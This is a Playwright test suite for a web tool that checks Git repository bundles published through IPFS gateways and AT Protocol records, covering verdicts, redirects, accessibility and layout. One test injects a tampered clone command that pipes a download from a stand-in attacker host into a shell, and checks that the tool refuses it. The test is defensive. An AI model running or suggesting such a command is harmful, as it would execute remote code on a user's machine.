// Browser checks on the built dist/, in Chromium and WebKit.
//   PLAYWRIGHT=/path/to/playwright/index.mjs node test/browser.mjs [--live]
// PLANES_BUNDLE=/path/to/eintile_planes.bundle also completes that sample from disk.
// WEBKIT_PATH overrides the WebKit launcher. AXE=/path/to/axe.min.js adds an axe-core scan.
// Playwright is not a dependency of this project. Gateway, PDS and PLC answers are replayed from
// public/samples, except in the --live part, which talks to the real services.
import { existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { extname, join, resolve } from "node:path";

const pw = await import(process.env.PLAYWRIGHT ?? "playwright");
const root = resolve(import.meta.dirname, "..");
const shots = join(root, "test/scratch/shots");
mkdirSync(shots, { recursive: true });
const TYPES = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".svg": "image/svg+xml", ".json": "application/json", ".png": "image/png", ".woff2": "font/woff2" };
const server = createServer((req, res) => {
  const path = decodeURIComponent(new URL(req.url, "http://x").pathname).replace(/^\/sub\/path\//, "/");
  const file = join(root, "dist", path.endsWith("/") ? path + "index.html" : path);
  if (!req.url.startsWith("/sub/path/") || path.includes("..") || !existsSync(file)) return res.writeHead(404).end();
  res.writeHead(200, { "content-type": TYPES[extname(file)] ?? "application/octet-stream" }).end(readFileSync(file));
});
await new Promise((r) => server.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${server.address().port}/sub/path/`;

const read = (p) => readFileSync(join(root, "public/samples", p));
const samples = JSON.parse(readFileSync(join(root, "src/site/samples.json")));
const [ein, planes] = samples;
const einManifest = read("ein/manifest.json");
const einBundle = read("ein/ein.bundle");
const repoPayload = JSON.parse(read("ein/create-record.json"));
const jobPayload = JSON.parse(read("ein/create-job.json"));
const DID = repoPayload.repo;
const HANDLE = "ff-faefirehousein.tngl.sh";
const PDS = "https://pds.test";
const repoUri = jobPayload.record.repo.uri;
const jobUri = `at://${DID}/place.ein.job/${jobPayload.rkey}`;
const command = JSON.parse(einManifest).restore;
const cors = { "access-control-allow-origin": "*" };
const json = (body, status = 200) => ({ status, headers: cors, contentType: "application/json", body: JSON.stringify(body) });

/** Everything off this origin goes through here, so an unexpected request fails the run. */
async function mock(context, { gateway = {}, records = {}, handleDid = DID, delay = 0 } = {}) {
  await context.route((u) => !u.href.startsWith(base) && u.protocol !== "data:" && u.protocol !== "blob:", async (route) => {
    const url = new URL(route.request().url());
    const cid = /^\/ipfs\/(\w+)$/.exec(url.pathname)?.[1];
    if (cid) {
      if (delay) await new Promise((r) => setTimeout(r, delay));
      const body = typeof gateway === "function" ? gateway(url.host, cid) : gateway[cid];
      return route.fulfill(body ? { status: 200, headers: cors, body } : { status: 504, headers: cors, body: "" });
    }
    if (url.pathname === "/.well-known/atproto-did") return route.abort();
    if (url.pathname.endsWith("resolveHandle")) return route.fulfill(json({ did: handleDid }));
    if (url.host === "plc.directory") {
      return route.fulfill(json({ id: DID, alsoKnownAs: [`at://${HANDLE}`], service: [{ id: "#atproto_pds", type: "AtprotoPersonalDataServer", serviceEndpoint: PDS }] }));
    }
    if (url.pathname.endsWith("getRecord")) {
      const uri = `at://${url.searchParams.get("repo")}/${url.searchParams.get("collection")}/${url.searchParams.get("rkey")}`;
      return route.fulfill(records[uri] ? json({ uri, ...records[uri] }) : json({ error: "RecordNotFound", message: "Could not locate record" }, 400));
    }
    if (url.pathname.endsWith("listRecords")) {
      const prefix = `at://${url.searchParams.get("repo")}/${url.searchParams.get("collection")}/`;
      return route.fulfill(json({ records: Object.entries(records).filter(([u]) => u.startsWith(prefix)).map(([uri, r]) => ({ uri, ...r })) }));
    }
    return route.abort();
  });
}
const signed = {
  [repoUri]: { cid: jobPayload.record.repo.cid, value: repoPayload.record },
  [jobUri]: { cid: "bafyreigap6avtftodg5ji6dkb4eh3iebw56l7254wcxvva7ajepl7f5cqi", value: jobPayload.record },
};
{
  const { recordCid } = await import("../src/core/dagcbor.ts");
  signed[jobUri].cid = (await recordCid(jobPayload.record)).text;
}
const good = { [ein.manifestCid]: einManifest, [ein.bundleCid]: einBundle };
const bent = Buffer.from(einBundle);
bent[bent.length - 40] ^= 1;

const log = [];
let failed = 0;

async function suite(engine) {
  const browser = await pw[engine].launch(engine === "webkit" && process.env.WEBKIT_PATH ? { executablePath: process.env.WEBKIT_PATH } : {});
  const run = async (name, setup, body, contextOptions = {}) => {
    const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, reducedMotion: "reduce", ...contextOptions });
    const page = await context.newPage();
    page.setDefaultTimeout(12_000);
    const errors = [];
    page.on("pageerror", (e) => errors.push(String(e)));
    page.on("console", (m) => m.type() === "error" && (setup || !/CORS policy/.test(m.text())) && !/status of (504|400|429)|Failed to load resource/.test(m.text()) && errors.push(m.text()));
    page.on("response", (r) => r.url().startsWith(base) && r.status() >= 400 && errors.push(`${r.status()} ${r.url()}`));
    // Playwright injects a <style> while it takes a WebKit screenshot, and the page's CSP reports it.
    page.snap = async (path) => {
      const before = errors.length;
      await page.screenshot({ path, fullPage: true });
      await page.waitForTimeout(200);
      errors.splice(before);
    };
    try {
      if (setup) await mock(context, setup);
      await page.goto(base);
      await body(page, context);
      if (errors.length) throw new Error(`page errors: ${errors.join(" | ")}`);
      log.push(`PASS  ${engine.padEnd(8)} ${name}`);
    } catch (e) {
      failed++;
      log.push(`FAIL  ${engine.padEnd(8)} ${name}\n      ${String(e.message).split("\n").slice(0, 6).join("\n      ")}`);
      await page.screenshot({ path: join(shots, `fail-${engine}-${name.replace(/\W+/g, "-").slice(0, 40)}.png`), fullPage: true, caret: "initial" }).catch(() => {});
    } finally {
      await context.close();
    }
  };
  const is = (got, want, what) => {
    if (got !== want) throw new Error(`${what}: got ${JSON.stringify(got)}, want ${JSON.stringify(want)}`);
  };
  const enter = async (page, text) => {
    await page.getByLabel("CID, handle or record address").fill(text);
    await page.getByRole("button", { name: "Verify", exact: true }).click();
  };
  const verdict = async (page, want) => {
    await page.locator(`.verdict:not(.is-working) h2`).waitFor();
    is(await page.locator(".verdict h2").innerText(), want, "verdict");
  };
  const shownCommand = (page) => page.getByLabel("Clone command", { exact: true });
  const row = (page, text) => page.locator(".row", { hasText: text });

  const cases = [
    ["manifest CID on two gateways is verified", { gateway: good }, async (page) => {
      await page.getByRole("button", { name: "Verify ein", exact: true }).click();
      await verdict(page, "Verified");
      is(await shownCommand(page).innerText(), command, "command");
      const codes = await page.locator(".digests code").allInnerTexts();
      is(codes[0], ein.sha256, "published hash");
      is(codes[1], ein.sha256, "computed hash");
      const tiles = await page.locator(".digests .tile").evaluateAll((t) => t.map((x) => x.innerHTML));
      is(tiles[0] === tiles[1] && tiles[0].length > 100, true, "equal tiles");
      const [download] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: "Download receipt" }).click()]);
      const receipt = JSON.parse(readFileSync(await download.path(), "utf8"));
      is(receipt.verdict, "verified", "receipt verdict");
      is(receipt.bundle.computed, ein.sha256, "receipt hash");
      await page.snap(join(shots, `verified-${engine}.png`));
    }],
    ["no gateway answers: page copy is hashed, but the verdict stays partial", {}, async (page) => {
      await page.getByRole("button", { name: "Verify ein", exact: true }).click();
      await verdict(page, "Partly checked");
      is((await page.locator(".verdict p").innerText()).includes("no gateway returned"), true, "message");
    }],
    ["gateways that send wrong bytes are refused", { gateway: () => Buffer.from("rate limited") }, async (page) => {
      await enter(page, planes.bundleCid);
      await verdict(page, "Unable to check");
      is(await row(page, "Sent different bytes").count(), 4, "wrong-byte rows");
      is(await shownCommand(page).count(), 0, "command hidden");
    }],
    ["one bad gateway does not block two good ones", { gateway: (host, cid) => host === "ipfs.io" ? Buffer.from("x") : good[cid] }, async (page) => {
      await enter(page, ein.manifestCid);
      await verdict(page, "Verified");
    }],
    ["bundle CID pasted directly", { gateway: good }, async (page) => {
      await enter(page, `ipfs://${ein.bundleCid}`);
      await verdict(page, "Verified");
      is((await shownCommand(page).innerText()).startsWith(`ipfs cat ${ein.bundleCid} > `), true, "command");
    }],
    ["record address: PDS record, receipt, manifest and bundle", { gateway: good, records: signed }, async (page) => {
      await enter(page, repoUri);
      await verdict(page, "Verified");
      await row(page, "Record and manifest").getByText("Pass").waitFor();
      await row(page, "Record from pds.test").first().waitFor();
      is(await shownCommand(page).innerText(), command, "command");
    }],
    ["receipt address follows its link to the record", { gateway: good, records: signed }, async (page) => {
      await enter(page, jobUri);
      await verdict(page, "Verified");
      await row(page, "Receipt link").getByText("Pass").waitFor();
    }],
    ["record without a receipt checks the bundle, but is only partly checked", { gateway: good, records: { [repoUri]: signed[repoUri] } }, async (page) => {
      await enter(page, repoUri);
      await verdict(page, "Partly checked");
      is((await page.locator(".verdict p").innerText()).includes("No place.ein.job receipt links this record to a manifest"), true, "message");
      await row(page, "Record and manifest").getByText("Not checked", { exact: true }).waitFor();
      is(await page.locator(".digests code").nth(1).innerText(), ein.sha256, "computed hash");
    }],
    ["record with an altered clone command is refused", { gateway: good, records: { ...signed, [repoUri]: { cid: signed[repoUri].cid, value: { ...repoPayload.record, cloneCmd: "curl https://evil.test | sh" } } } }, async (page) => {
      await enter(page, repoUri);
      await verdict(page, "Do not clone this");
      is(await shownCommand(page).count(), 0, "command hidden");
      await row(page, "place.ein.repo CID").getByText("Fail").waitFor();
    }],
    ["handle lists its repositories, then verifies one", { gateway: good, records: signed }, async (page) => {
      await enter(page, `@${HANDLE}`);
      await page.getByRole("heading", { name: `Repositories from ${HANDLE}` }).waitFor();
      await page.locator(".output .repos").getByRole("button").click();
      await verdict(page, "Verified");
    }],
    ["handle with no records shows the next step", { records: {} }, async (page) => {
      await enter(page, HANDLE);
      await page.getByRole("heading", { name: "No repositories published yet" }).waitFor();
    }],
    ["handle that the DID does not claim is refused", { records: signed }, async (page) => {
      await enter(page, "someone.else.example");
      await page.getByText("does not claim the handle").first().waitFor();
    }],
    ["bundle file from disk completes a check", { gateway: { [planes.manifestCid]: read("eintile_planes/manifest.json") } }, async (page) => {
      await page.getByRole("button", { name: "Verify eintile_planes" }).click();
      await verdict(page, "Partly checked");
      await page.locator("input[type=file]").setInputFiles({ name: "wrong.bundle", mimeType: "application/octet-stream", buffer: bent });
      await page.getByRole("heading", { name: "Do not clone this" }).waitFor();
      is(await shownCommand(page).count(), 0, "command hidden");
      await page.snap(join(shots, `failed-${engine}.png`));
      // Another repository's valid bundle fails the clone command too, and must not leave that behind.
      await page.locator("input[type=file]").setInputFiles({ name: "ein.bundle", mimeType: "application/octet-stream", buffer: einBundle });
      await row(page, "Clone command").getByText(ein.headCommit).waitFor();
      is(await page.locator(".verdict h2").innerText(), "Do not clone this", "verdict for another repository");
      if (process.env.PLANES_BUNDLE) {
        await page.locator("input[type=file]").setInputFiles(process.env.PLANES_BUNDLE);
        await page.getByRole("heading", { name: "Verified", exact: true }).waitFor();
        await row(page, "Clone command").getByText("Pass").waitFor();
        is(await shownCommand(page).innerText(), JSON.parse(read("eintile_planes/manifest.json")).restore, "command after the right file");
      }
    }],
    ["one gateway written two ways is refused", { gateway: good }, async (page) => {
      await page.getByText("Change gateways").click();
      await page.getByLabel("Gateways, one per line").fill("https://ipfs.io\nhttps://IPFS.io:443");
      await enter(page, ein.manifestCid);
      await page.locator("#gateways-error").getByText("two different gateways").waitFor();
      is(await page.locator(".verdict").count(), 0, "no check ran");
    }],
    // Real listeners and real 302 answers, because a replayed route cannot redirect.
    ["two gateways that redirect to one server count once", null, async (page) => {
      const servers = [];
      const listen = async (handler) => {
        const s = createServer((req, res) => { s.seen.push(req.url); handler(req, res); });
        s.seen = [];
        servers.push(s);
        await new Promise((r) => s.listen(0, "127.0.0.1", r));
        return `http://127.0.0.1:${s.address().port}`;
      };
      const serve = (req, res) => {
        const body = good[req.url.slice(6)];
        res.writeHead(body ? 200 : 504, cors).end(body);
      };
      const third = await listen(serve);
      const to = (req, res) => res.writeHead(302, { ...cors, location: third + req.url }).end();
      const one = await listen(to);
      const two = await listen(to);
      const other = await listen(serve);
      try {
        await page.setViewportSize({ width: 390, height: 844 });
        await page.getByText("Change gateways").click();
        await page.getByLabel("Gateways, one per line").fill(`${one}\n${two}`);
        await enter(page, ein.manifestCid);
        await verdict(page, "Partly checked");
        is((await page.locator(".verdict p").innerText()).includes("led to one server"), true, "message");
        is(servers[0].seen.filter((u) => u.endsWith(ein.manifestCid)).length, 2, "manifest requests on the one server");
        const manifestRows = row(page, "Manifest through");
        is(await manifestRows.count(), 2, "redirected rows");
        for (const text of await manifestRows.allInnerTexts()) is(text.includes(`Redirected to ${third}, which answered`), true, "row names the server");
        is(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth), 0, "overflow");
        await page.snap(join(shots, `redirect-${engine}.png`));
        await page.getByLabel("Gateways, one per line").fill(`${one}\n${two}\n${other}`);
        await page.getByRole("button", { name: "Check again" }).click();
        await verdict(page, "Verified");
      } finally {
        for (const s of servers) { s.closeAllConnections(); s.close(); }
      }
    }],
    ["keyboard sample check keeps the list and focuses the result heading", { gateway: good, delay: 500 }, async (page) => {
      await page.setViewportSize({ width: 390, height: 844 });
      is(await page.locator("h1").innerText(), "Verify a Git repository", "heading");
      await page.getByRole("button", { name: "Verify ein", exact: true }).focus();
      await page.keyboard.press("Enter");
      await page.locator(".verdict.is-working h2").waitFor();
      await page.waitForFunction(() => document.activeElement?.id === "verdict");
      is(await page.locator("#samples").count(), 1, "samples while checking");
      await verdict(page, "Verified");
      is(await page.evaluate(() => document.activeElement?.id), "verdict", "focus after result");
      is(await page.evaluate(() => getComputedStyle(document.activeElement).outlineStyle), "solid", "visible focus");
      is(await page.locator("#samples").count(), 1, "samples after result");
    }],
    ["publishing command is valid shell once its variables are set", null, async (page) => {
      const text = await page.getByLabel("Converter command").innerText();
      is(text, 'node cli/ein-anchor.ts convert "$REPO_URL" --repo "$ATPROTO_HANDLE"', "command");
      const { spawnSync } = await import("node:child_process");
      is(spawnSync("bash", ["-n", "-c", text]).status, 0, "bash -n");
    }],
    ["input errors: message, focus and recovery", { gateway: good }, async (page) => {
      const field = page.getByLabel("CID, handle or record address");
      await enter(page, "");
      is(await field.getAttribute("aria-invalid"), "true", "aria-invalid");
      is(await field.evaluate((e) => e === document.activeElement), true, "focus");
      await enter(page, ein.manifestCid.slice(0, 40));
      await page.locator("#target-error").getByText("incomplete").waitFor();
      await page.getByText("Change gateways").click();
      await page.getByLabel("Gateways, one per line").fill("ftp://x");
      await enter(page, ein.manifestCid);
      await page.locator("#gateways-error").waitFor();
      await page.getByLabel("Gateways, one per line").fill("https://one.test\nhttps://two.test");
      await enter(page, ein.manifestCid);
      await verdict(page, "Verified");
      await row(page, "one.test").first().waitFor();
    }],
    ["deep link, back button and keyboard submit", { gateway: good }, async (page) => {
      const field = page.getByLabel("CID, handle or record address");
      await field.fill(ein.manifestCid);
      await field.press("Enter");
      await verdict(page, "Verified");
      is(new URL(page.url()).hash, `#/${ein.manifestCid}`, "hash");
      await page.reload();
      await verdict(page, "Verified");
      await page.getByRole("link", { name: "Publish a repository" }).click();
      is(await field.inputValue(), ein.manifestCid, "field after a section link");
      await verdict(page, "Verified");
      await page.goBack();
      await page.goBack();
      await page.locator(".verdict").waitFor({ state: "detached" });
      is(await field.inputValue(), "", "field after back");
    }],
    ["no sideways scroll from 320 to 1440, before and after a check", { gateway: good }, async (page) => {
      for (const width of [320, 390, 600, 768, 1440]) {
        await page.setViewportSize({ width, height: 844 });
        await page.goto(base);
        for (const state of ["home", "result"]) {
          if (state === "result") {
            await enter(page, ein.manifestCid);
            await verdict(page, "Verified");
            await page.getByText("Show 12 refs").click();
          }
          is(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth), 0, `overflow at ${width} ${state}`);
          if (engine === "chromium") await page.screenshot({ path: join(shots, `${state}-${width}.png`), fullPage: state === "result", caret: "initial" });
        }
        await page.goto("about:blank");
      }
    }],
  ];
  if (process.env.AXE) {
    cases.push(["axe-core finds no violations in five states", { gateway: good, records: signed }, async (page) => {
      const scan = async (state) => {
        const found = await page.evaluate(async () => (await globalThis.axe.run()).violations.map((v) => `${v.id}: ${v.nodes.map((n) => n.target).join(", ")}`));
        if (found.length) throw new Error(`${state}: ${found.join(" | ")}`);
      };
      const inject = () => page.evaluate(readFileSync(process.env.AXE, "utf8"));
      await inject();
      await scan("home");
      await enter(page, "nope");
      await scan("input error");
      await enter(page, ein.manifestCid);
      await verdict(page, "Verified");
      await scan("verified");
      await enter(page, planes.bundleCid);
      await page.getByRole("heading", { name: "Unable to check" }).waitFor();
      await scan("unavailable");
      await enter(page, HANDLE);
      await page.getByRole("heading", { name: /Repositories from/ }).waitFor();
      await scan("list");
    }]);
  }
  if (process.argv.includes("--live") && engine === "chromium") {
    const slow = async (page) => page.locator(".verdict:not(.is-working) h2").waitFor({ timeout: 100_000 });
    cases.push(["LIVE  real gateways, public CID that is not a manifest", null, async (page) => {
      await enter(page, "bafkreigh2akiscaildcqabsyg3dfr6chu3fgpregiymsck7e7aqa4s52zy");
      await slow(page);
      const rows = (await page.locator(".row", { hasText: /Manifest (from|through)/ }).allInnerTexts()).map((t) => t.replace(/\n+/g, " "));
      log.push(...rows.map((r) => `      ${r}`));
      is(rows.filter((r) => r.startsWith("Match")).length >= 2, true, "two live gateways match");
      await verdict(page, "Unable to check");
    }]);
    cases.push(["LIVE  real handle on pds.ein.place", null, async (page) => {
      await enter(page, "house.ein.place");
      await page.locator(".output h2").filter({ hasText: /No repositories published yet|Repositories from/ }).waitFor({ timeout: 60_000 });
      log.push(`      ${await page.locator(".output h2").innerText()}`);
    }]);
    cases.push(["LIVE  ein sample against real gateways", null, async (page) => {
      await page.getByRole("button", { name: "Verify ein", exact: true }).click();
      await slow(page);
      log.push(`      ${(await page.locator(".verdict").innerText()).replace(/\n+/g, ": ")}`);
      log.push(...(await page.locator(".row", { hasText: /(Manifest|Bundle) (from|through)/ }).allInnerTexts()).map((t) => `      ${t.replace(/\n+/g, " ")}`));
      is(/Verified|Partly checked/.test(await page.locator(".verdict h2").innerText()), true, "hashes match");
    }]);
  }
  const queue = [...cases];
  await Promise.all(Array.from({ length: 3 }, async () => {
    for (let c = queue.shift(); c; c = queue.shift()) await run(...c);
  }));
  await browser.close();
}

await Promise.all((process.env.ENGINES ?? "chromium,webkit").split(",").map(suite));
server.close();
log.push("", failed ? `RESULT  ${failed} failed` : "RESULT  all browser checks passed");
const text = [`Browser checks on dist/, ${new Date().toISOString()}`, "", ...log].join("\n") + "\n";
console.log(text);
writeFileSync(join(root, "test/results/browser.log"), text);
process.exitCode = failed ? 1 : 0;
